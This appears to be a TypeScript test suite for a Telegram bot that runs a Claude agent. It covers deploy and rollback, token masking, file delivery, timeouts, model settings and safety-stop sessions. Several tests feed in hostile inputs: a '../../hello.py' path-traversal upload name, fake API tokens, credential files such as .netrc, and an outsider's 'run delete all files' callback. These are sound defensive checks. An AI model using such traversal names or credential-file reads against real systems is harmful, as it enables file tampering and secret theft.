  await tap('updateok ' + tokenOf(), 999); assert.deepEqual(done, [], 'only the owner can confirm');
  await tap('updateok deadbeef'); assert.deepEqual(done, []); assert.match(replies.at(-1)!, /expired/);
  await bot.handle(message('/update')); await tap('updateok ' + tokenOf()); await bot.pendingDeployWork;
  assert.deepEqual(done, ['backup a', 'deploy b']);
  assert.deepEqual({ ...store.data.update, startedAt: undefined }, { previousDeployId: 'dep-live', previousCommit: live.commit, targetCommit: target, deployId: 'dep-new', startedAt: undefined });
  for (let i = 0; i < 200 && !replies.some(r => /Update failed/.test(r)); i++) await new Promise(r => setTimeout(r, 5));
  assert.match(replies.find(r => /Update failed/.test(r))!, /build failed\). The old version keeps running/);
  assert.equal(store.data.update!.result, 'build_failed');
  done.length = 0; backupFails = true;
  await bot.handle(message('/update')); await tap('updateok ' + tokenOf()); await bot.pendingDeployWork;
  assert.deepEqual(done, ['backup a'], 'a failed backup stops the update before deploying'); assert.match(replies.at(-1)!, /Backup failed, so nothing was deployed/);
  await bot.handle(message('/update')); await tap('updateno ' + tokenOf()); assert.match(replies.at(-1)!, /cancelled/);
});

test('/de_update rolls back to the saved previous deploy after a tap, falling back to a deploy of the previous commit', async () => {
  const { bot, replies, panels, store, sender } = await setup();
  const done: string[] = []; let rollbackFails = false;
  bot.updates = { liveDeploy: async () => ({ id: 'dep-new', commit: 'b'.repeat(40), status: 'live' }), mainCommit: async () => 'b'.repeat(40), changes: async () => [], backup: async () => 'snap',
    compare: async () => ({ status: 'identical', titles: [] }), pendingDeploy: async () => undefined,
    deploy: async commit => { done.push('deploy ' + commit.slice(0, 1)); return 'dep-redeploy'; },
    deployStatus: async id => ({ id, commit: 'a'.repeat(40), status: 'live' }),
    rollback: async id => { done.push('rollback ' + id); if (rollbackFails) throw new UpdateError('Render returned HTTP 500.'); return 'dep-rollback'; } };
  bot.updatePollMs = 5;
  await bot.handle(message('/de_update')); assert.match(replies.at(-1)!, /nothing to roll back/i);
  store.data.update = { previousDeployId: 'dep-live', previousCommit: 'a'.repeat(40), targetCommit: 'b'.repeat(40), deployId: 'dep-new', startedAt: new Date().toISOString() };
  const tokenOf = () => panels.at(-1)!.buttons.flat().find(b => b.callback_data.startsWith('deupdateok '))!.callback_data.split(' ')[1];
  const tap = (data: string, from = 123) => bot.callback({ id: 'r', from: { id: from }, message: { ...message(''), message_id: sender.panelMessageId(123, 'update') }, data });
  await bot.handle(message('/de_update')); assert.match(panels.at(-1)!.text, /aaaaaaa/);
  await tap('deupdateok ' + tokenOf(), 999); assert.deepEqual(done, [], 'only the owner can roll back');
  await tap('deupdateok ' + tokenOf());
  assert.deepEqual(done, ['rollback dep-live']); assert.match(replies.at(-1)!, /Rollback started/);
  assert.equal(store.data.update!.rollbackDeployId, 'dep-rollback');
  done.length = 0; rollbackFails = true;
  await bot.handle(message('/de_update')); await tap('deupdateok ' + tokenOf());
  assert.deepEqual(done, ['rollback dep-live', 'deploy a'], 'fallback: deploy the saved previous commit');
  assert.equal(store.data.update!.rollbackDeployId, 'dep-redeploy');
  await bot.handle(message('/de_update')); await tap('deupdateno ' + tokenOf()); assert.match(replies.at(-1)!, /cancelled/i);
});

test('after /update the new version reports itself live once, or rolls back by itself when its self-check fails', async () => {
  const { bot, replies, store } = await setup();
  const done: string[] = [];
  bot.updates = { liveDeploy: async () => ({ id: 'dep-new', commit: 'b'.repeat(40), status: 'live' }), mainCommit: async () => 'b'.repeat(40), changes: async () => [], backup: async () => 'snap',
    compare: async () => ({ status: 'identical', titles: [] }), pendingDeploy: async () => undefined,
    deploy: async commit => { done.push('deploy ' + commit.slice(0, 1)); return 'dep-redeploy'; }, deployStatus: async id => ({ id, commit: 'a'.repeat(40), status: 'live' }),
    rollback: async id => { done.push('rollback ' + id); return 'dep-rollback'; } };
  bot.updatePollMs = 5;
  const record = () => ({ previousDeployId: 'dep-live', previousCommit: 'a'.repeat(40), targetCommit: 'b'.repeat(40), deployId: 'dep-new', startedAt: new Date().toISOString() });
  store.data.update = record();
  await bot.reportUpdate('c'.repeat(40)); assert.equal(replies.length, 0, 'another commit is not this update');
  await bot.reportUpdate(undefined); assert.equal(replies.length, 0);
  await bot.reportUpdate('b'.repeat(40), true);
  assert.match(replies.at(-1)!, /Update live: bbbbbbb \(was aaaaaaa\)\. Self-check passed: config, state, Telegram, agent test/);
  assert.equal(store.data.update!.result, 'live'); assert.ok(store.data.update!.reportedAt);
  await bot.reportUpdate('b'.repeat(40), true); assert.equal(replies.length, 1, 'reported once');
  assert.deepEqual(done, []);
  store.data.update = record(); replies.length = 0;
  await bot.reportUpdate('b'.repeat(40), false);
  assert.deepEqual(done, ['rollback dep-live']); assert.match(replies.join('\n'), /failed its self-check.*Rolling back to aaaaaaa/s);
  assert.equal(store.data.update!.result, 'self_check_failed'); assert.equal(store.data.update!.rollbackDeployId, 'dep-rollback');
});

test('Render and GitHub keys never reach Telegram, even if an error text carried one', async () => {
  const { bot, replies, panels, config } = await setup();
  config.updateKeys = ['rnd_secret_test_value', 'github_pat_secret_test_value'];
  const updates = { liveDeploy: async (): Promise<{ id: string; commit: string; status: string }> => { throw new UpdateError('Render said rnd_secret_test_value is wrong'); }, mainCommit: async () => 'b'.repeat(40), changes: async () => [],
    compare: async () => ({ status: 'ahead' as const, titles: [] as string[] }), pendingDeploy: async () => undefined,
    backup: async () => 'snap', deploy: async () => 'd', deployStatus: async (id: string) => ({ id, commit: '', status: 'live' }), rollback: async () => 'r' };
  bot.updates = updates;
  await bot.handle(message('/update'));
  updates.liveDeploy = async () => ({ id: 'dep', commit: 'a'.repeat(40), status: 'live' });
  updates.compare = async () => ({ status: 'ahead' as const, titles: ['Use github_pat_secret_test_value here'] });
  await bot.handle(message('/update'));
  const shown = JSON.stringify([replies, panels]);
  assert.doesNotMatch(shown, /rnd_secret_test_value|github_pat_secret_test_value/);
  assert.ok(replies.length + panels.length >= 2);
});

test('changed files are sent in the background, so the next owner message starts at once', async () => {
  const prompts: string[] = []; let release!: () => void; const gate = new Promise<void>(resolve => { release = resolve; });
  const { bot, sender, replies, files } = await setup({ async run(request, emit) {
    prompts.push(request.prompt); await emit({ type: 'session', id: 'files-chat' });
    if (prompts.length === 1) { await mkdir(path.join(request.cwd, 'output'), { recursive: true }); await writeFile(path.join(request.cwd, 'output', 'report.csv'), 'a,b'); }
    return { text: 'Done ' + prompts.length, session: 'files-chat', cumulativeCost: 0 };
  } });
  const send = sender.sendFile.bind(sender);
  sender.sendFile = async (chat: number, name: string, bytes: Uint8Array) => { await gate; return send(chat, name, bytes); };
  const until = async (check: () => boolean) => { for (let i = 0; i < 400 && !check(); i++) await new Promise(r => setTimeout(r, 5)); return check(); };
  try {
    await bot.handle(message('make the report'));
    assert.ok(await until(() => replies.some(r => r.includes('Done 1'))));
    assert.ok(await until(() => replies.some(r => /Sending .*file/.test(r))));
    await bot.handle(message('next question'));
    assert.ok(await until(() => prompts.length === 2), 'the next task starts while the file is still uploading');
    assert.equal(files.length, 0);
  } finally { release(); }
  assert.ok(await until(() => files.includes('report.csv')));
  await bot.idle();
});

test('an image Telegram refuses as a photo is sent as a document instead of being dropped', async () => {
  const { bot, sender, files, replies } = await setup({ async run(request, emit) {
    await emit({ type: 'session', id: 'png-chat' }); await mkdir(path.join(request.cwd, 'output'), { recursive: true });
    await writeFile(path.join(request.cwd, 'output', 'chart.png'), 'not-really-a-png');
    return { text: 'Chart ready', session: 'png-chat', cumulativeCost: 0 };
  } });
  const photos: string[] = [];
  (sender as { sendPhoto?: (c: number, name: string) => Promise<void> }).sendPhoto = async (_c, name) => { photos.push(name); throw new TelegramError(400); };
  await bot.handle(message('draw the chart')); await bot.idle();
  assert.deepEqual(photos, ['chart.png']); assert.deepEqual(files, ['chart.png']);
  assert.ok(!replies.some(r => /automatic delivery failed/.test(r)));
});

test('/files lists only output/ (sorted, capped) and never names private-looking documents', async () => {
  const { bot, replies, dataDir } = await setup();
  const root = path.join(dataDir, 'workspaces', 'default'); await mkdir(path.join(root, 'output'), { recursive: true }); await mkdir(path.join(root, 'data'), { recursive: true });
  for (let i = 0; i < 60; i++) await writeFile(path.join(root, 'output', `row-${String(i).padStart(2, '0')}.csv`), 'x');
  await writeFile(path.join(root, 'data', 'notes.txt'), 'x'); await writeFile(path.join(root, 'secret-plan.txt'), 'x');
  await writeFile(path.join(root, 'output', 'a-report.xlsx'), 'x'); await writeFile(path.join(root, 'output', 'aadhaar_front.jpg'), 'x'); await writeFile(path.join(root, 'output', 'Client_SIGNATURE.png'), 'x');
  await bot.handle(message('/files'));
  const text = replies.at(-1)!, lines = text.split('\n').filter(l => /\.(csv|xlsx|jpg|png|txt)$/.test(l));
  assert.ok(lines.length <= 25, 'capped'); assert.equal(lines[0], 'output/a-report.xlsx'); assert.deepEqual(lines, [...lines].sort());
  assert.doesNotMatch(text, /data\/|notes|secret-plan/); assert.doesNotMatch(text, /aadhaar|signature/i); assert.match(text, /2 private-looking file/); assert.match(text, /more file/);
  const empty = await setup(); await empty.bot.handle(message('/files')); assert.match(empty.replies.at(-1)!, /No files in output/);
});

test('/get sends key files on explicit request (owner full access); credential content and unreadable files give clear reasons', async () => {
  const { bot, replies, files, dataDir } = await setup();
  const root = path.join(dataDir, 'workspaces', 'default'); await mkdir(path.join(root, '.secrets'), { recursive: true });
  await writeFile(path.join(root, '.secrets', 'keys.txt'), 'x'); await writeFile(path.join(root, 'kaggle.json'), '{}'); await writeFile(path.join(root, '.netrc'), 'x');
  await writeFile(path.join(root, 'notes.txt'), 'hf token hf_' + 'a1B2'.repeat(9)); await writeFile(path.join(root, 'ok.txt'), 'plain'); await writeFile(path.join(root, 'locked.txt'), 'x');
  const { chmod } = await import('node:fs/promises'); await chmod(path.join(root, 'locked.txt'), 0o000);
  for (const f of ['.secrets/keys.txt', 'kaggle.json', '.netrc']) { await bot.handle(message('/get ' + f)); }
  await bot.handle(message('/get notes.txt')); assert.match(replies.at(-1)!, /API key or token/);
  if (process.getuid?.() !== 0) { await bot.handle(message('/get locked.txt')); assert.match(replies.at(-1)!, /permission/); }
  await bot.handle(message('/get ok.txt')); assert.deepEqual(files, ['keys.txt', 'kaggle.json', '.netrc', 'ok.txt']);
});

test('a progress indicator that cannot be deleted is neutralised, so no helper text stays behind as a message', async () => {
  const { bot, sender, indicators } = await setup({ async run(_request, emit) {
    await emit({ type: 'session', id: 'helper-chat' }); await emit({ type: 'progress', text: 'Review tuition chat (Nov 16)' });
    return { text: 'Done', session: 'helper-chat', cumulativeCost: 0 };
  } });
  sender.remove = async () => { throw new Error('message can\'t be deleted'); };
  await bot.handle(message('audit the chats')); await bot.idle();
  assert.equal(indicators.at(-1), 'Finished.');
});

test('an API failure tells the owner the reason and offers a Retry button for that task', async () => {
  const { bot, replies, panels, store } = await setup({ async run(_r, emit) { await emit({ type: 'session', id: 'api-chat' }); throw new AgentApiError('model_not_found', 'The selected Claude model is unavailable to this API key. Check model access.'); } });
  await bot.handle(message('make the sheet')); await bot.idle();
  assert.match(replies.join('\n'), /model is unavailable/);
  const id = store.data.tasks![0].id;
  assert.ok(panels.at(-1)!.buttons.flat().some(b => b.callback_data === 'taskretry ' + id));
  assert.match(panels.at(-1)!.text, /Retry/);
});

test('an album and its caption start one task together, and a pending caption is kept when the instruction comes later', async () => {
  const { bot, calls } = await setup();
  bot.albumDelayMs = 20;
  await bot.handle({ ...photo('a', 'album-1'), caption: 'MAY DATA' }); await bot.handle(photo('b', 'album-1'));
  for (let i = 0; i < 200 && !calls.length; i++) await new Promise(r => setTimeout(r, 5));
  await bot.idle();
  assert.equal(calls.length, 1, 'one task for the whole album');
  assert.match(calls[0].prompt, /MAY DATA/); assert.equal((calls[0].prompt.match(/uploads\//g) ?? []).length, 2);
  assert.equal((calls[0].prompt.match(/MAY DATA/g) ?? []).length, 1, 'caption once');
  await bot.handle(message('/batch')); await bot.handle({ ...photo('c'), caption: 'June bills' });
  await bot.handle(message('make the sheet')); await bot.idle();
  assert.match(calls.at(-1)!.prompt, /June bills/); assert.match(calls.at(-1)!.prompt, /make the sheet/);
});

test('a message carrying a recognizable token gets a delete warning and the token is masked in the archive and preview', async () => {
  const { bot, calls, replies, store, dataDir } = await setup();
  const token = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8';
  await bot.handle(message('use this token ' + token + ' for the repo')); await bot.idle();
  assert.match(replies.join('\n'), /looks like a GitHub token/i); assert.match(replies.join('\n'), /Delete/);
  assert.ok(calls[0].prompt.includes(token), 'the agent still gets what the owner sent');
  assert.ok(!store.data.tasks![0].displayPrompt!.includes(token));
  const archive = await new ChatArchive(path.join(dataDir, 'bot/chats'), []).read(store.data.sessions.default);
  assert.ok(!JSON.stringify(archive).includes(token)); assert.match(JSON.stringify(archive), /\[hidden GitHub token\]/);
});

test('work continues beyond the former daily cap without budget reservations', async () => {
  const { bot, store, calls, replies } = await setup();
  for (let i = 0; i < 7; i++) {
    await bot.handle(message(`Task ${i}`)); await bot.idle();
  }
  assert.equal(calls.length, 7);
  assert.equal(store.data.lastJob?.status, 'completed');
  assert.equal(Object.hasOwn(store.data, 'daily'), false);
  assert.equal(Object.hasOwn(store.data.lastJob!, 'reserved'), false);
  await bot.handle(message('/status'));
  assert.match(replies.at(-1)!, /Spending cap: none/);
  assert.ok(!replies.some(r => /reserved budget|daily.*budget.*reached/i.test(r)));
});

test('document uploads use unique safe paths and caption starts work', async () => {
  const { bot, calls, dataDir } = await setup();
  const m = { ...message(''), document: { file_id: 'file-1', file_name: '../../hello.py', file_size: 8 }, caption: 'Read this file' };
  await bot.handle(m); await bot.idle();
  const uploads = path.join(dataDir, 'workspaces', 'default', 'uploads');
  const names = await readdir(uploads);
  assert.equal(names.length, 1);
  assert.equal(await readFile(path.join(uploads, names[0]), 'utf8'), 'uploaded');
  assert.ok(calls[0].prompt.includes('uploads/'));
  assert.ok(calls[0].prompt.includes('Read this file'));
});

test('failed model runs release busy state without leaking exception data', async () => {
  const { bot, store, replies } = await setup({ async run() { throw new Error('test-only-secret'); } });
  await bot.handle(message('first')); await bot.idle();
  assert.equal(store.data.active, null);
  assert.equal(store.data.lastJob?.status, 'failed');
  assert.ok(!replies.join('').includes('test-only-secret'));
});

test('project names matching Object prototype properties start without a phantom session', async () => {
  const { bot, calls } = await setup();
  await bot.handle(message('/project constructor'));
  await bot.handle(message('first')); await bot.idle();
  assert.equal(calls[0].session, undefined);
});

test('each owner steer moves the task deadline forward, capped at 90 minutes (B4) from the start', async () => {
  let abortedAt = 0; let began!: () => void; const started = new Promise<void>(resolve => { began = resolve; });
  const runner: Runner = { async run(_request, _emit, abort) {
    began();
    await new Promise<void>((_resolve, reject) => abort.signal.addEventListener('abort', () => { abortedAt = Date.now(); reject(new Error('aborted')); }, { once: true }));
    throw new Error('unreachable');
  } };
  const { bot, config, store } = await setup(runner);
  config.timeoutMs = 150;
  await bot.handle(message('work')); await started;
  const first = store.data.tasks![0].deadlineAt!;
  await new Promise(resolve => setTimeout(resolve, 100));
  const steeredAt = Date.now(); await bot.handle(message('one more thing')); await bot.idle();
  assert.ok(Date.parse(store.data.tasks![0].deadlineAt!) > Date.parse(first));
  assert.ok(abortedAt - steeredAt >= 140, 'the time limit restarts from the latest owner message');
  assert.equal(store.data.tasks![0].failureKind, 'timeout');
  const start = '2026-11-24T10:00:00.000Z', limit = 20 * 60_000;
  assert.equal(extendedDeadline(start, '2026-11-24T10:20:00.000Z', limit, Date.parse('2026-11-24T10:15:00.000Z')), '2026-11-24T10:35:00.000Z');
  assert.equal(extendedDeadline(start, '2026-11-24T10:50:00.000Z', limit, Date.parse('2026-11-24T10:55:00.000Z')), '2026-11-24T11:15:00.000Z');
  assert.equal(extendedDeadline(start, '2026-11-24T11:20:00.000Z', limit, Date.parse('2026-11-24T11:25:00.000Z')), '2026-11-24T11:30:00.000Z', 'hard cap 90 minutes');
  assert.equal(extendedDeadline(start, '2026-11-24T14:00:00.000Z', 240 * 60_000, Date.parse('2026-11-24T13:59:00.000Z')), '2026-11-24T14:00:00.000Z', 'a longer configured limit is its own cap');
  assert.equal(extendedDeadline(start, '2026-11-24T10:20:00.000Z', limit, Date.parse('2026-11-24T10:01:00.000Z')), '2026-11-24T10:21:00.000Z');
});

test('B4: effect/progress/step activity keeps a task alive past its idle limit; it stops once idle', async () => {
  let abortedAt = 0, lastActivity = 0;
  const runner: Runner = { async run(_request, emit, abort) {
    const start = Date.now();
    while (Date.now() - start < 400) { abort.signal.throwIfAborted(); await emit({ type: 'progress', text: 'Working' }); lastActivity = Date.now(); await new Promise(r => setTimeout(r, 30)); }
    abort.signal.throwIfAborted();
    await new Promise<void>((_resolve, reject) => abort.signal.addEventListener('abort', () => { abortedAt = Date.now(); reject(new Error('aborted')); }, { once: true }));
    throw new Error('unreachable');
  } };
  const { bot, config, store } = await setup(runner); config.timeoutMs = 150;
  await bot.handle(message('work')); await bot.idle();
  const task = store.data.tasks![0]; assert.equal(task.failureKind, 'timeout');
  assert.ok(abortedAt - Date.parse(task.startedAt!) >= 400, 'activity extended the deadline'); assert.ok(abortedAt - lastActivity >= 100, 'stops after the idle budget');
});
test('B4: JOB_TIMEOUT_MINUTES is clamped so timers cannot overflow', () => {
  const env = { TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'test-only', DATA_DIR: '/tmp/x' };
  assert.equal(loadConfig({ ...env, JOB_TIMEOUT_MINUTES: '100000' }).timeoutMs, 240 * 60_000); assert.equal(loadConfig(env).timeoutMs, 20 * 60_000);
});

test('timeout still aborts bounded work without a spending cap', async () => {
  const runner: Runner = { async run(_request, _emit, abort) {
    abort.signal.throwIfAborted();
    await new Promise<void>((_resolve, reject) => abort.signal.addEventListener('abort', () => reject(new Error('aborted')), { once: true }));
    throw new Error('unreachable');
  } };
  const { bot, config, store, replies } = await setup(runner);
  config.timeoutMs = 20;
  await bot.handle(message('work')); await bot.idle();
  assert.equal(store.data.lastJob?.status, 'cancelled');
  assert.ok(replies.some(r => r.includes('time limit') && !r.includes('20 minutes') && /after \d+ seconds/.test(r)));
  assert.equal(store.data.tasks![0].failureKind, 'timeout');
  assert.equal((await StateStore.open(store.file)).data.tasks![0].failureKind, 'timeout');
});

test('/model buttons come from the model list by family; state only ever stores ids the previous version accepts', async () => {
  const { bot, calls, store, panels, config } = await setup();
  const page = JSON.parse(await readFile(path.join(import.meta.dirname, 'fixtures-models-2026-11-25.json'), 'utf8'));
  store.data.modelCatalog = { fetchedAt: new Date().toISOString(), models: parseModels(page) };
  config.modelFamilies.push('haiku');
  await bot.handle(message('/model'));
  const buttons = panels.at(-1)!.buttons.flat();
  assert.deepEqual(buttons.filter(b => b.callback_data.startsWith('model ')).map(b => [b.text.replace('✓ ', ''), b.callback_data]),
    [['Fable 5.2', 'model fable'], ['Opus 5.5', 'model opus'], ['Sonnet 5.5', 'model sonnet'], ['Haiku 5.5', 'model haiku']]);
  await bot.callback({ id: 'm', from: { id: 123 }, message: { ...message(''), message_id: 90 }, data: 'model haiku' });
  assert.deepEqual(store.data.settings && { model: store.data.settings.model, family: store.data.settings.family }, { model: 'claude-opus-5-5', family: 'haiku' });
  await bot.handle(message('haiku work')); await bot.idle();
  assert.equal(calls[0].settings?.model, 'claude-haiku-5-5');
  await bot.handle(message('/model claude-fable-5-2'));
  assert.equal(store.data.settings?.model, 'claude-fable-5-1'); assert.equal(store.data.settings?.family, undefined);
  const legacy = ['claude-fable-5-1', 'claude-opus-5-5', 'claude-sonnet-5-5'];
  const saved = JSON.parse(await readFile(store.file, 'utf8'));
  assert.ok(legacy.includes(saved.settings.model)); assert.ok(saved.tasks.every((t: { settings?: { model: string } }) => !t.settings || legacy.includes(t.settings.model)));
});

test('fast mode follows the fast price table and effort buttons follow the model\'s supported levels', async () => {
  const { bot, calls, store, panels, replies } = await setup();
  await bot.handle(message('/model sonnet')); await bot.handle(message('/fast on'));
  await bot.handle(message('/fast'));
  assert.match(replies.at(-1)!, /Fast mode applies to: Fable 5\.2, Opus 5\.5/);
  await bot.handle(message('sonnet work')); await bot.idle();
  assert.equal(calls[0].settings?.fast, false, 'Sonnet 5.5 has no fast price');
  store.data.modelCatalog = { fetchedAt: new Date().toISOString(), models: [{ id: 'claude-sonnet-4-6', label: 'Claude Sonnet 4.6', family: 'sonnet', createdAt: '2027-02-17T00:00:00Z', efforts: ['low', 'medium', 'high', 'max'] }] };
  await bot.handle(message('/efforts xhigh'));
  assert.match(replies.at(-1)!, /low, medium, high, max/);
  store.data.settings!.effort = 'xhigh';
  await bot.handle(message('/efforts'));
  assert.deepEqual(panels.at(-1)!.buttons.flat().filter(b => b.callback_data.startsWith('efforts ')).map(b => b.callback_data), ['efforts low', 'efforts medium', 'efforts high', 'efforts max']);
  await bot.handle(message('effort work')); await bot.idle();
  assert.equal(calls[1].settings?.effort, 'high', 'an unsupported saved level runs at the nearest lower supported level');
  assert.equal(store.data.settings!.effort, 'xhigh', 'the saved choice is kept');
});

test('model controls persist across restarts, validate choices, and reach each job', async () => {
  const { bot, calls, store, replies, dataDir } = await setup();
  await bot.handle(message('/model sonnet'));
  await bot.handle(message('/efforts medium'));
  await bot.handle(message('work')); await bot.idle();
  assert.equal(calls[0].settings?.model, 'claude-sonnet-5-5');
  assert.equal(calls[0].settings?.effort, 'medium');
  assert.equal(calls[0].settings?.fast, false);
  await bot.handle(message('/model opus'));
  await bot.handle(message('/efforts high'));
  await bot.handle(message('work')); await bot.idle();
  assert.equal(calls[1].settings?.model, 'claude-opus-5-5');
  assert.equal(calls[1].settings?.fast, true);
  await bot.handle(message('/model fable'));
  await bot.handle(message('fable task')); await bot.idle();
  assert.equal(calls[2].settings?.model, 'claude-fable-5-2', 'the newest Fable runs');
  assert.equal(store.data.settings?.model, 'claude-fable-5-1', 'state keeps the old id so a rolled-back version still loads it');
  assert.equal(calls[2].settings?.fast, true, 'Fable 5.2 is in the fast-mode price table');
  assert.equal(store.data.settings?.fast, true);
  await bot.handle(message('/efforts nonsense'));
  assert.match(replies.at(-1)!, /low.*medium.*high/i);
  const reopened = await StateStore.open(path.join(dataDir, 'bot', 'state.json'));
  assert.deepEqual(reopened.data.settings, store.data.settings);
});

test('temporary thinking is removed on success and failure, without job/cost banners', async () => {
  const success = await setup();
  await success.bot.handle(message('hello')); await success.bot.idle();
  assert.match(success.indicators[0], /Thinking/);
  assert.deepEqual(success.deleted, [99]);
  assert.deepEqual(success.replies, ['Task complete']);
  const failure = await setup({ async run() { throw new Error('private'); } });
  await failure.bot.handle(message('hello')); await failure.bot.idle();
  assert.deepEqual(failure.deleted, [99]);
  assert.ok(!failure.replies.join('').match(/Job [a-f0-9]|Started job|cumulative estimate/));
});

test('/new chat archives conversations; /session resumes them and shared memory stays enabled', async () => {
  const { bot, store, calls, replies, panels } = await setup();
  await bot.handle(message('first')); await bot.idle();
  await bot.handle(message('/new chat'));
  assert.equal(store.data.sessions.default, undefined);
  await bot.handle(message('second')); await bot.idle();
  await bot.handle(message('/session session-1'));
  await bot.handle(message('third')); await bot.idle();
  assert.equal(calls[2].session, 'session-1');
  await bot.handle(message('/session'));
  assert.match(replies.at(-1)!, /second/);
  assert.ok(panels.at(-1)!.buttons.flat().some(b => b.callback_data === 'session session-2'));
  await bot.handle(message('/memory'));
  assert.match(replies.at(-1)!, /ON/);
  await bot.handle(message('/memory off'));
  await bot.handle(message('fourth')); await bot.idle();
  assert.equal(calls[3].memoryEnabled, false);
});

test('fallback SDK versions appear once in the menu and selecting an old ID resumes the latest version', async () => {
  let count = 0; const requests: AgentRequest[] = [];
  const { bot, panels, store } = await setup({ async run(request, emit) {
    requests.push(request); count++;
    if (count === 1) { await emit({ type: 'session', id: 'original' }); await request.sessions!.rename('original', 'Invoice review', 'manual'); }
    await emit({ type: 'session', id: 'recovered' });
    return { session: 'recovered', text: 'Ready', cumulativeCost: 0 };
  } });
  await bot.handle(message('Review invoice')); await bot.idle();
  await bot.handle(message('/session'));
  assert.match(panels.at(-1)!.text, /1 chats/);
  assert.equal(panels.at(-1)!.buttons.flat().filter(b => b.callback_data.startsWith('session ')).length, 1);
  assert.match(panels.at(-1)!.text, /Invoice review/);
  await bot.handle(message('/new chat'));
  await bot.handle(message('/session original'));
  assert.equal(store.data.sessions.default, 'recovered');
  await bot.handle(message('Continue')); await bot.idle();
  assert.equal(requests[1].session, 'recovered');
});

test('/fresh seeds only verified successful work and waits for a new instruction without resuming the refused chat', async () => {
  const requests: AgentRequest[] = []; let n = 0;
  const { bot, store, panels, dataDir } = await setup({ async run(request, emit) {
    requests.push(request); n++; await emit({ type: 'session', id: n <= 2 ? 'source-session' : 'fresh-session' });
    if (n === 2) throw new AgentSafetyError('cyber');
    return { session: n <= 2 ? 'source-session' : 'fresh-session', text: n === 1 ? 'Completed the invoice workbook in output/invoice.xlsx.' : 'Continuing with the totals.', cumulativeCost: 0 };
  } });
  await bot.handle(message('Prepare invoice')); await bot.idle();
  await bot.handle(message('REFUSED_REQUEST_WITH_RAW_ATTACHMENT')); await bot.idle();
  assert.ok(panels.some(p => /safety system stopped/.test(p.text)));
  // The stopped chat was already switched to a fresh one; /fresh still works from the original chat.
  await bot.handle(message('/session source-session')); await bot.handle(message('/fresh'));
  assert.equal(n, 2); assert.equal(store.data.sessions.default, undefined);
  assert.match(panels.at(-1)!.text, /invoice workbook/); assert.ok(!panels.at(-1)!.text.includes('REFUSED_REQUEST'));
  const reopened = await StateStore.open(store.file); assert.ok(Object.values(reopened.data.freshContexts ?? {}).some(c => c.includes('invoice workbook')));
  await bot.handle(message('Continue with totals')); await bot.idle();
  assert.equal(requests[2].session, undefined); assert.match(requests[2].prompt, /invoice workbook/);
  assert.ok(!requests[2].prompt.includes('REFUSED_REQUEST')); assert.ok(!requests[2].resumeContext?.includes('REFUSED_REQUEST'));
  assert.equal(store.data.memoryEnabled, true); assert.equal(store.data.sessions.default, 'fresh-session');
  const old = await new ChatArchive(path.join(dataDir, 'bot/chats'), []).read('source-session');
  assert.ok(old.some(t => t.text.includes('REFUSED_REQUEST'))); assert.ok(store.data.conversations!.some(c => c.id === 'source-session'));
});

test('after a safety stop the next message in that chat starts fresh with a summary, without resuming the stopped transcript', async () => {
  const requests: AgentRequest[] = []; let n = 0;
  const { bot, store, panels } = await setup({ async run(request, emit) {
    requests.push(request); n++; await emit({ type: 'session', id: n <= 2 ? 'source-session' : 'fresh-session' });
    if (n === 2) throw new AgentSafetyError('cyber');
    return { session: n <= 2 ? 'source-session' : 'fresh-session', text: n === 1 ? 'Completed the invoice workbook in output/invoice.xlsx.' : 'Continuing with the totals.', cumulativeCost: 0 };
  } });
  await bot.handle(message('Prepare invoice')); await bot.idle();
  await bot.handle(message('REFUSED_REQUEST_TEXT')); await bot.idle();
  assert.match(panels.at(-1)!.text, /Reason reported: cyber/);
  assert.match(panels.at(-1)!.text, /next message here starts a fresh conversation/i);
  await bot.handle(message('Continue with totals')); await bot.idle();
  assert.equal(requests[2].session, undefined, 'the stopped transcript is not resumed');
  assert.match(requests[2].prompt, /invoice workbook/);
  assert.ok(!requests[2].prompt.includes('REFUSED_REQUEST')); assert.ok(!requests[2].resumeContext?.includes('REFUSED_REQUEST'));
  assert.equal(store.data.sessions.default, 'fresh-session');
});

test('background work remains alive after the model turn and a new chat, then notifies its source session', async () => {
  let jobId = '';
  const { bot, store, replies, dataDir } = await setup({ async run(request, emit) {
    await emit({ type: 'session', id: 'background-source' });
    await writeFile(path.join(request.cwd, 'monitor.mjs'), "setTimeout(() => console.log('BACKGROUND_AFTER_CHAT'), 600);");
    jobId = (await request.workspace!.background!.start({ name: 'Monitor', runtime: 'node', script: 'monitor.mjs' })).id;
    return { session: 'background-source', text: 'Monitor is running.', cumulativeCost: 0 };
  } });
  try {
    await bot.handle(message('Monitor the task in the background')); await bot.idle();
    assert.equal(bot.background.list()[0].status, 'running');
    await bot.handle(message('/new')); assert.equal(store.data.sessions.default, undefined);
    await bot.background.wait(jobId); await bot.background.tick();
    assert.ok(replies.some(r => r === '✅ Background job “Monitor”: completed. Output: /background'), 'W48-10: one plain status line, no pasted log');
    assert.ok(!replies.some(r => r.includes('BACKGROUND_AFTER_CHAT')));
    const archive = await new ChatArchive(path.join(dataDir, 'bot/chats'), []).read('background-source');
    assert.ok(archive.some(t => t.text.includes('BACKGROUND_AFTER_CHAT')));
  } finally { await bot.stop(); }
});

test('new chat clears the screen; selecting an old session displays paginated saved previews', async () => {
  const { bot, replies, screens } = await setup();
  await bot.handle(message('My first question')); await bot.idle();
  await bot.handle(message('/new chat'));
  assert.ok(screens.length > 0);
  assert.ok(!replies.some(x => x === 'Task complete'));
  await bot.handle(message('Second conversation')); await bot.idle();
  await bot.handle(message('/session session-1'));
  assert.ok(replies.some(x => x.includes('You\nMy first question')));
  assert.ok(replies.some(x => x.includes('Claude\nTask complete')));
  assert.ok(replies.some(x => x.includes('Chat overview · Page 1/1')));
  assert.ok(!replies.some(x => x.includes('Second conversation')));
});

test('owner buttons edit panels in place; outsider callbacks cannot change settings', async () => {
  const { bot, store, panels, acknowledgements } = await setup();
  const callback = { id: 'cb1', from: { id: 123 }, message: { ...message(''), message_id: 88 }, data: 'model sonnet' };
  await bot.callback({ ...callback, from: { id: 666 } });
  assert.equal(store.data.settings, undefined);
  assert.equal(acknowledgements.length, 0);
  await bot.callback(callback);
  assert.equal((store.data.settings as { model: string } | undefined)?.model, 'claude-sonnet-5-5');
  assert.equal(panels.at(-1)?.editId, 88);
  assert.ok(panels.at(-1)?.buttons.flat().some(x => x.callback_data === 'model opus'));
  await bot.callback({ ...callback, data: 'run delete all files' });
  assert.equal(store.data.active, null);
});

